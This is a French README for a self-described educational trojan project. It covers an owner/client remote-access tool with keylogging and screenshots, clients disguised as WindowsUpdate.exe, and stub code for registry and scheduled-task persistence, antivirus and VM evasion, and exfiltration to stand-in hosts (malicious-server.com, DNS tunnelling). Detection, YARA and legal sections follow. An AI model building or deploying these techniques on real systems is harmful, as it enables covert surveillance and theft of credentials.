# TROJAN EDUCATIF - GUIDE PÉDAGOGIQUE COMPLET
===============================================

⚠️ **ATTENTION: CECI EST UN OUTIL ÉDUCATIF UNIQUEMENT!**
📚 **Objectif**: Formation en cybersécurité et sensibilisation aux menaces
❌ **INTERDIT**: Utilisation à des fins malveillantes
🏫 **Public cible**: Étudiants, formateurs, professionnels de la cybersécurité

## 📋 Table des Matières

1. [Introduction aux Trojans](#introduction)
2. [Architecture du Projet](#architecture)
3. [Guide d'Installation](#installation)
4. [Utilisation Éducative](#utilisation)
5. [Analyse des Techniques](#techniques)
6. [Méthodes de Détection](#detection)
7. [Contre-mesures](#contremesures)
8. [Aspects Légaux](#legal)
9. [Ressources Supplémentaires](#ressources)

## 1. Introduction aux Trojans {#introduction}

### Qu'est-ce qu'un Trojan?

Un **cheval de Troie** (Trojan) est un type de malware qui se fait passer pour un programme légitime tout en exécutant des actions malveillantes en arrière-plan. Contrairement aux virus, les trojans ne se répliquent pas automatiquement.

### Caractéristiques principales:

- **Déguisement**: Se fait passer pour un logiciel utile
- **Accès distant**: Permet le contrôle à distance de la machine infectée
- **Furtivité**: Tente de passer inaperçu
- **Persistance**: Survit aux redémarrages du système
- **Communication**: Établit une connexion avec un serveur de contrôle

### Types de Trojans:

1. **RAT (Remote Access Trojan)**: Accès distant complet
2. **Banking Trojans**: Vol d'informations bancaires
3. **Ransomware**: Chiffrement des fichiers contre rançon
4. **Keyloggers**: Enregistrement des frappes clavier
5. **Botnets**: Contrôle de réseaux d'ordinateurs infectés

## 2. Architecture du Projet {#architecture}

### Structure des dossiers:

```
Trojan_Educational_Demo/
├── server/
│   ├── owner.py              # Programme serveur (owner.exe)
│   └── owner.exe             # Exécutable serveur (généré)
├── client/
│   ├── client.py             # Programme client (client.exe)
│   └── client.exe            # Exécutable client (généré)
├── scripts/
│   ├── trojan_functions.js   # Fonctions JavaScript avancées
│   └── generate_executables.py # Générateur d'exécutables
├── dist/                     # Exécutables finaux
│   ├── owner.exe
│   ├── client.exe
│   ├── WindowsUpdate.exe     # Client déguisé
│   ├── SystemCheck.exe       # Client déguisé
│   └── autorun_demo.bat      # Script de démarrage
└── README.md                 # Cette documentation
```

### Architecture Client-Serveur:

```
[ATTAQUANT]                    [VICTIME]
    │                              │
    │         Internet             │
    │    ┌─────────────────┐       │
    │    │                 │       │
    ▼    ▼                 ▼       ▼
┌─────────────┐         ┌─────────────┐
│ owner.exe   │◄────────┤ client.exe  │
│ (Serveur)   │         │ (Trojan)    │
│             │         │             │
│ • Écoute    │         │ • Se cache  │
│ • Contrôle  │         │ • Collecte  │
│ • Commandes │         │ • Persiste  │
└─────────────┘         └─────────────┘
```

## 3. Guide d'Installation {#installation}

### Prérequis:

- Python 3.7+
- Connexion Internet (pour installer les dépendances)
- Windows, Linux ou macOS
- Droits d'administrateur (pour certaines fonctionnalités)

### Installation étape par étape:

1. **Cloner/Télécharger le projet**:
   ```bash
   # Si depuis Git
   git clone <repository-url>
   cd Trojan_Educational_Demo
   ```

2. **Installer les dépendances Python**:
   ```bash
   pip install pyinstaller
   # Aucune autre dépendance requise (utilise uniquement la bibliothèque standard)
   ```

3. **Générer les exécutables**:
   ```bash
   cd scripts
   python generate_executables.py
   ```

4. **Vérifier la génération**:
   ```bash
   ls ../dist/
   # Devrait afficher: owner.exe, client.exe, et les versions déguisées
   ```

### Configuration réseau (optionnelle):

Pour tester sur un réseau local, modifiez l'adresse IP dans `client.py`:

```python
# Ligne à modifier dans client.py
self.server_host = '192.168.1.100'  # IP du serveur
```

## 4. Utilisation Éducative {#utilisation}

### Scénario de démonstration:

#### Étape 1: Préparation de l'environnement

1. **Machine serveur (attaquant)**:
   - Exécuter `owner.exe`
   - Noter l'adresse IP et le port d'écoute
   - Préparer les commandes de test

2. **Machine cliente (victime)**:
   - Configurer l'IP du serveur dans le client
   - Préparer l'environnement de test (machine virtuelle recommandée)

#### Étape 2: Démarrage du serveur

```bash
# Sur la machine attaquant
cd dist
./owner.exe

# Sortie attendue:
🎯 [SERVEUR EDUCATIF] Écoute sur 0.0.0.0:4444
⚠️  ATTENTION: CECI EST UN OUTIL EDUCATIF UNIQUEMENT!
📚 Objectif: Comprendre le fonctionnement des trojans
```

#### Étape 3: Infection simulée

```bash
# Sur la machine victime
cd dist
./client.exe

# Ou version déguisée:
./WindowsUpdate.exe
```

#### Étape 4: Contrôle à distance

Dans l'interface du serveur:

```
👑 [OWNER] > list
📊 CLIENTS CONNECTÉS:
• client_0: 192.168.1.101 (connecté à 2024-01-15 14:30:22)

👑 [OWNER] > screenshot client_0
📤 Commande envoyée à client_0: screenshot
📸 [client_0] Capture d'écran sauvée: screenshot_client_0_1705320622.png

👑 [OWNER] > keylog client_0
📤 Commande envoyée à client_0: start_keylog
⌨️  [client_0] Frappes enregistrées: Utilisateur tape: 'password123'...
```

### Commandes disponibles:

| Commande | Description | Exemple |
|----------|-------------|---------|
| `list` | Lister les clients connectés | `list` |
| `screenshot <id>` | Capturer l'écran | `screenshot client_0` |
| `keylog <id>` | Activer l'enregistrement des frappes | `keylog client_0` |
| `cmd <id>` | Envoyer une commande personnalisée | `cmd client_0` |
| `help` | Afficher l'aide | `help` |
| `quit` | Arrêter le serveur | `quit` |

## 5. Analyse des Techniques {#techniques}

### A. Techniques d'infection

#### 1. **Déguisement (Social Engineering)**

```python
# Exemples de noms trompeurs utilisés par les trojans
disguised_names = [
    "WindowsUpdate.exe",      # Mise à jour Windows
    "SystemCheck.exe",        # Vérification système
    "SecurityUpdate.exe",     # Mise à jour sécurité
    "DriverUpdate.exe",       # Mise à jour pilotes
    "TempCleaner.exe"         # Nettoyeur temporaire
]
```

**Objectif éducatif**: Montrer comment les noms trompeurs induisent les utilisateurs en erreur.

#### 2. **Vecteurs d'infection courants**:
- Pièces jointes email malveillantes
- Téléchargements depuis des sites compromis
- Clés USB infectées
- Exploits de vulnérabilités
- Ingénierie sociale

### B. Techniques de persistance

#### 1. **Registre Windows**:

```python
def simulateRegistryPersistence(self):
    # Clé de registre pour démarrage automatique
    registry_key = "HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"
    value_name = "WindowsUpdateCheck"
    executable_path = "C:\\Users\\%USERNAME%\\AppData\\Local\\WindowsUpdate.exe"
```

#### 2. **Tâches planifiées**:

```python
def simulateScheduledTask(self):
    task_name = "WindowsUpdateCheck"
    schedule = "hourly"  # Toutes les heures
    executable = "WindowsUpdate.exe"
```

#### 3. **Services Windows**:

```python
def simulateServiceInstallation(self):
    service_name = "WinUpdateSvc"
    display_name = "Windows Update Service Helper"
    start_type = "automatic"
```

### C. Techniques d'évasion

#### 1. **Détection d'antivirus**:

```javascript
simulateAntivirusCheck: function() {
    const commonAntivirus = [
        "avast", "kaspersky", "norton", "mcafee", "avira",
        "bitdefender", "eset", "trend", "sophos", "malwarebytes"
    ];
    
    // Si antivirus détecté → réduire l'activité
    if (antivirusDetected) {
        return { action: "reduce_activity" };
    }
}
```

#### 2. **Détection d'environnement virtuel**:

```javascript
simulateVirtualEnvironmentCheck: function() {
    const vmIndicators = [
        "VirtualBox", "VMware", "QEMU", "Hyper-V", "Parallels"
    ];
    
    // Si VM détectée → arrêter l'exécution
    if (isVirtualMachine) {
        return { action: "terminate" };
    }
}
```

#### 3. **Délais d'attente (Sleep Evasion)**:

```javascript
simulateSleepEvasion: function(seconds = 300) {
    // Attendre pour éviter les sandboxes avec timeout court
    setTimeout(continueExecution, seconds * 1000);
}
```

### D. Techniques de communication

#### 1. **Communication HTTP standard**:

```python
def send_data_http(self, data):
    url = "http://malicious-server.com/collect"
    encoded_data = base64.b64encode(json.dumps(data).encode())
    # POST request avec données chiffrées
```

#### 2. **DNS Tunneling**:

```python
def dns_tunneling(self, message):
    encoded = base64.b64encode(message.encode())
    dns_query = f"{encoded}.malware.example.com"
    # Résolution DNS pour transférer des données
```

#### 3. **Communication chiffrée**:

```python
def encrypt_communication(self, data, key):
    # XOR simple pour la démonstration
    encrypted = ''.join(chr(ord(c) ^ ord(key[i % len(key)])) for i, c in enumerate(data))
    return base64.b64encode(encrypted.encode())
```

## 6. Méthodes de Détection {#detection}

### A. Détection comportementale

#### 1. **Analyse du trafic réseau**:

```bash
# Commandes pour surveiller le trafic
netstat -an | grep :4444         # Connexions suspectes
tcpdump -i any port 4444         # Capture de paquets
wireshark                        # Analyse approfondie
```

#### 2. **Surveillance des processus**:

```bash
# Windows
tasklist | findstr client.exe
wmic process list full

# Linux
ps aux | grep client
lsof -i :4444                   # Ports ouverts
```

#### 3. **Analyse des fichiers**:

```bash
# Vérification de signatures
file client.exe
strings client.exe | grep -i "malware"
objdump -x client.exe           # Analyse binaire
```

### B. Détection par signatures

#### 1. **Hachages de fichiers**:

```python
import hashlib

def calculate_file_hash(filename):
    with open(filename, 'rb') as f:
        file_hash = hashlib.sha256(f.read()).hexdigest()
    return file_hash

# Vérifier contre des bases de données de malwares
```

#### 2. **Règles YARA**:

```yara
rule EducationalTrojan {
    meta:
        description = "Détection du trojan éducatif"
        author = "Security Team"
    
    strings:
        $string1 = "TROJAN EDUCATIF"
        $string2 = "owner.exe"
        $string3 = "client.exe"
        $network = "socket.connect"
    
    condition:
        2 of ($string*) and $network
}
```

### C. Détection par l'analyse dynamique

#### 1. **Sandbox automatisée**:

```python
def analyze_in_sandbox(executable_path):
    # Exécuter dans un environnement isolé
    # Surveiller les actions: fichiers, registre, réseau
    # Générer un rapport de comportement
    pass
```

#### 2. **Honeypots**:

```python
def setup_honeypot():
    # Serveur factice pour attirer les trojans
    # Enregistrer toutes les tentatives de connexion
    # Analyser les techniques utilisées
    pass
```

## 7. Contre-mesures {#contremesures}

### A. Prévention

#### 1. **Formation des utilisateurs**:
- Sensibilisation aux techniques d'ingénierie sociale
- Reconnaissance des fichiers suspects
- Bonnes pratiques de sécurité
- Méfiance envers les téléchargements

#### 2. **Sécurisation du système**:

```bash
# Mise à jour système
# Windows
sfc /scannow                    # Vérification intégrité
dism /online /cleanup-image /restorehealth

# Linux  
sudo apt update && sudo apt upgrade
sudo rkhunter --check          # Détection rootkits
```

#### 3. **Configuration sécurisée**:

```powershell
# PowerShell - Restriction d'exécution
Set-ExecutionPolicy Restricted

# Contrôle de compte utilisateur (UAC)
# Activation du pare-feu Windows
netsh advfirewall set allprofiles state on

# Désactivation des services non nécessaires
sc config "ServiceName" start=disabled
```

### B. Détection et réponse

#### 1. **Surveillance en temps réel**:

```python
# Script de surveillance des connexions suspectes
import psutil
import socket

def monitor_suspicious_connections():
    for conn in psutil.net_connections():
        if conn.raddr and conn.raddr.port == 4444:
            print(f"⚠️  Connexion suspecte détectée: {conn}")
            # Alerter l'administrateur
            # Bloquer la connexion si nécessaire
```

#### 2. **Nettoyage automatisé**:

```python
def clean_trojan_infection():
    # 1. Arrêter les processus malveillants
    # 2. Supprimer les fichiers suspects
    # 3. Nettoyer le registre
    # 4. Supprimer la persistance
    # 5. Analyser les dommages
    pass
```

### C. Outils de sécurité recommandés

#### 1. **Antivirus/Anti-malware**:
- Windows Defender (intégré à Windows)
- Malwarebytes
- Kaspersky
- Bitdefender
- ESET

#### 2. **Outils d'analyse**:
- Process Monitor (ProcMon)
- Process Explorer
- TCPView
- Autoruns
- Wireshark

#### 3. **Outils de nettoyage**:
- RKill
- AdwCleaner
- ComboFix (avec précaution)
- MBAM (Malwarebytes)

## 8. Aspects Légaux {#legal}

### ⚖️ Cadre légal

#### En France:
- **Code pénal, article 323-1**: Accès frauduleux à un système informatisé
- **Code pénal, article 323-2**: Entrave au fonctionnement d'un système
- **Code pénal, article 323-3**: Introduction de données dans un système
- **Loi Godfrain (1988)**: Base de la cybercriminalité en France

**Sanctions**: Jusqu'à 5 ans d'emprisonnement et 150 000€ d'amende

#### International:
- **Convention de Budapest (2001)**: Coopération internationale
- **RGPD**: Protection des données personnelles
- **Computer Fraud and Abuse Act (USA)**: Loi fédérale américaine

### ✅ Usages autorisés:

1. **Formation et éducation**:
   - Cours de cybersécurité
   - Certifications (CISSP, CEH, etc.)
   - Recherche académique

2. **Tests de pénétration légaux**:
   - Accord écrit préalable
   - Périmètre défini
   - Rapport de sécurité

3. **Recherche en sécurité**:
   - Environnement contrôlé
   - Publication académique
   - Amélioration des défenses

### ❌ Usages interdits:

1. **Attaques non autorisées**:
   - Infection de systèmes tiers
   - Vol de données
   - Chantage/extorsion

2. **Distribution malveillante**:
   - Partage sans avertissements
   - Modification pour nuire
   - Vente d'outils malveillants

### 📋 Recommandations légales:

1. **Documentation**: Conservez tous les accords et autorisations
2. **Limitation**: Utilisez uniquement sur vos propres systèmes
3. **Transparence**: Informez sur la nature éducative
4. **Responsabilité**: Assumez la responsabilité des usages

## 9. Ressources Supplémentaires {#ressources}

### 📚 Documentation technique:

1. **MITRE ATT&CK Framework**:
   - [https://attack.mitre.org/](https://attack.mitre.org/)
   - Techniques et tactiques des attaquants
   - Matrices de détection

2. **OWASP (Open Web Application Security Project)**:
   - [https://owasp.org/](https://owasp.org/)
   - Top 10 des vulnérabilités
   - Guides de sécurité

3. **NIST Cybersecurity Framework**:
   - [https://www.nist.gov/cyberframework](https://www.nist.gov/cyberframework)
   - Cadre de gestion des risques
   - Bonnes pratiques

### 🎓 Formations et certifications:

1. **Certifications reconnues**:
   - **CEH (Certified Ethical Hacker)**: Tests de pénétration éthiques
   - **CISSP**: Sécurité des systèmes d'information
   - **CISM**: Gestion de la sécurité de l'information
   - **GSEC**: Sécurité SANS

2. **Plateformes d'apprentissage**:
   - **Cybrary**: Cours gratuits en cybersécurité
   - **SANS Training**: Formation avancée
   - **Coursera**: Cours universitaires
   - **edX**: Programmes académiques

### 🛠️ Outils d'analyse et de test:

1. **Environnements de test**:
   - **VirtualBox**: Machines virtuelles gratuites
   - **VMware**: Virtualisation professionnelle
   - **Docker**: Conteneurs isolés
   - **Sandboxie**: Isolation d'applications

2. **Distributions Linux sécurisées**:
   - **Kali Linux**: Tests de pénétration
   - **Parrot Security**: Sécurité et forensique
   - **TAILS**: Navigation anonyme
   - **Qubes OS**: Sécurité par isolation

3. **Laboratoires en ligne**:
   - **TryHackMe**: Défis pratiques
   - **HackTheBox**: Machines virtuelles à pirater
   - **OverTheWire**: Wargames de sécurité
   - **VulnHub**: Machines vulnérables

### 📖 Lectures recommandées:

1. **Livres techniques**:
   - "The Art of Memory Forensics" - Michael Hale Ligh
   - "Malware Analyst's Cookbook" - Michael Ligh
   - "Practical Malware Analysis" - Michael Sikorski
   - "Hacking: The Art of Exploitation" - Jon Erickson

2. **Standards et guides**:
   - **ISO 27001/27002**: Gestion de la sécurité
   - **ENISA Guidelines**: Agence européenne de cybersécurité
   - **RFC Security**: Standards IETF

### 🌐 Communautés et forums:

1. **Communautés professionnelles**:
   - **(ISC)² Community**: Professionnels certifiés
   - **ISACA**: Gouvernance IT
   - **SANS Community**: Partage de connaissances
   - **IEEE Computer Society**: Recherche académique

2. **Forums techniques**:
   - **Stack Overflow**: Questions techniques
   - **Reddit /r/netsec**: Actualités sécurité
   - **SecurityFocus**: Vulnérabilités et exploits
   - **Krebs on Security**: Blog de référence

---

## ⚠️ Avertissement Final

Ce projet a été créé **exclusivement à des fins éducatives** pour:

✅ **Former** les professionnels de la cybersécurité
✅ **Sensibiliser** aux menaces informatiques  
✅ **Améliorer** les défenses des systèmes
✅ **Enseigner** les techniques de détection

❌ **Ne jamais utiliser** à des fins malveillantes
❌ **Ne pas déployer** sur des systèmes non autorisés
❌ **Ne pas modifier** pour contourner les sécurités
❌ **Ne pas distribuer** sans les avertissements appropriés

**L'utilisation malveillante de ces outils est illégale et peut entraîner des poursuites pénales.**

### 📞 Support et questions:

Pour toute question concernant l'utilisation éducative de ce projet:
- Consultez la documentation complète
- Respectez les aspects légaux de votre juridiction  
- Utilisez uniquement dans des environnements contrôlés
- Signaler tout usage abusif détecté

---

**Créé avec 🛡️ pour améliorer la sécurité informatique - Utilisez de manière éthique et légale!**